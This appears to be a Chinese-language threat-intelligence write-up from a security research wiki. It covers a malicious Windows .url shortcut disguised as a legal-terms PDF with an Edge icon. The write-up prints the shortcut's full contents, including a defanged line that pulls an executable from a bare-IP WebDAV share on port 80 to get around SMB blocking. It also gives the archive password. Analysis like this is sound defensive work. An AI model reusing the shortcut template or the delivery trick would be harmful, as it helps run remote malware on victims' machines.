# [sample] WinURL_WebDAV_2026Jun_TermsConditions_EdgeIconPort80_4679ac1b（2026-06-09 法务条款 `Terms_Conditions.pdf.url`：Edge 图标伪装与裸 IP `@80` WebDAV 投递实样）

* **攻击类型**：其他用户行为诱骗 · 快捷方式图标伪装与裸 IP `@80` WebDAV 远程载荷投递
* **活跃时间与地区**：2026-06-09 首次捕获（MalwareBazaar 入库） · 面向 Windows 企业与办公终端；原档案未披露具体受害地区、感染规模与涉案金额
* **涉事软件与样本**：
  * **诱饵文件名与载体**：`Terms_Conditions.pdf.url`（MalwareBazaar 元数据记录交付名；Windows `InternetShortcut` 纯文本，体积 `255` 字节）
  * **恶意家族与图标伪装**：`Port80-WebDAV-URL` · `IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe`、`IconIndex=11`
  * **远程投递共享（已去活）**：`file://\\2[.]27[.]160[.]147@80\share\New_Terms_Conditions_agrm_confirm_Jun8[.]exe`（远端 `.exe` 载荷未包含于当前单包归档内）
  * **SHA-256**：`4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d`（加密归档 SHA-256：`fe7ee99bae89378163b340223bf85d62ff8675798937918e290ae3ccf81e90a0`，体积 `489` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Port80-WebDAV-URL_4679ac1b5a27_4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Port80-WebDAV-URL_4679ac1b5a2767b3.url`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：法务条款外衣与 `msedge.exe` 图标视觉伪装

* **行为序列与强迫交互**：
  1. 攻击者以法务合同条款名义投递 255 字节 `.url` 文件（元数据记录交付名为 `Terms_Conditions.pdf.url`），依靠 Windows 隐藏已知快捷方式后缀营造 PDF 文档外观。
  2. 样本设置 `IconFile=...\msedge[.]exe` 与 `IconIndex=11`，借用浏览器合法程序图标掩饰其网络快捷方式属性，全文不含密码输入框或权限引导弹窗。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.url` 实体仅包含快捷方式配置字段）。

#### 阶段 2：双击触发裸 IP `@80` WebDAV 共享连接

* **行为序列与强迫交互**：
  1. 受害者双击图标后，系统解析 `URL=file://\\2[.]27[.]160[.]147@80\share\New_Terms_Conditions_agrm_confirm_Jun8[.]exe`，经 WebDAV 重定向器以 HTTP 80 端口连接裸 IP 远端共享。
  2. `@80` 端口语法在网络层显式避开 445/SMB 常用封禁端口，同时不依赖公网域名解析。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：远程拉取可执行体与静态边界

* **行为序列与强迫交互**：
  1. 共享访问建立后，系统尝试从远端目录拉取 `New_Terms_Conditions_agrm_confirm_Jun8[.]exe` 执行。
  2. 静态边界：本地归档仅保存该 255 字节 `.url` 文本，远端 `.exe` 本体未落盘，其具体木马家族与后渗透能力在静态下无法直接确认。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **非常规 CLSID 模板与裸 IP `@80` WebDAV 路径（已去活）**：
  * 全文为 255 字节明文文本，使用非常规头段 `[{001261A0-0000-0000-A000-000000001213}]` 与 `Prop3=19,2`（与同期 `f141db13` 样本呈现一致的生成模板结构），结合 `msedge[.]exe` 图标引用指向裸 IP 80 端口共享可执行体：
```ini
[{001261A0-0000-0000-A000-000000001213}]
Prop3=19,2
[InternetShortcut]
IconIndex=11
IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe
IDList=
URL=file://\\2[.]27[.]160[.]147@80\share\New_Terms_Conditions_agrm_confirm_Jun8[.]exe
HotKey=0
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于原档案记录与本地落盘实样静态核验整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d/](https://bazaar.abuse.ch/sample/4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d/)
  * **完整 SHA-256**：`4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d`（加密归档 SHA-256：`fe7ee99bae89378163b340223bf85d62ff8675798937918e290ae3ccf81e90a0`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Port80-WebDAV-URL_4679ac1b5a27_4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Port80-WebDAV-URL_4679ac1b5a2767b3.url`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\4679ac1b5a2767b3\4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d.url`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\4679ac1b5a2767b37c2631ebdb6a9e2c54439029ec3464984ba452b06e1da49d.zip`（归档密码 `infected`）
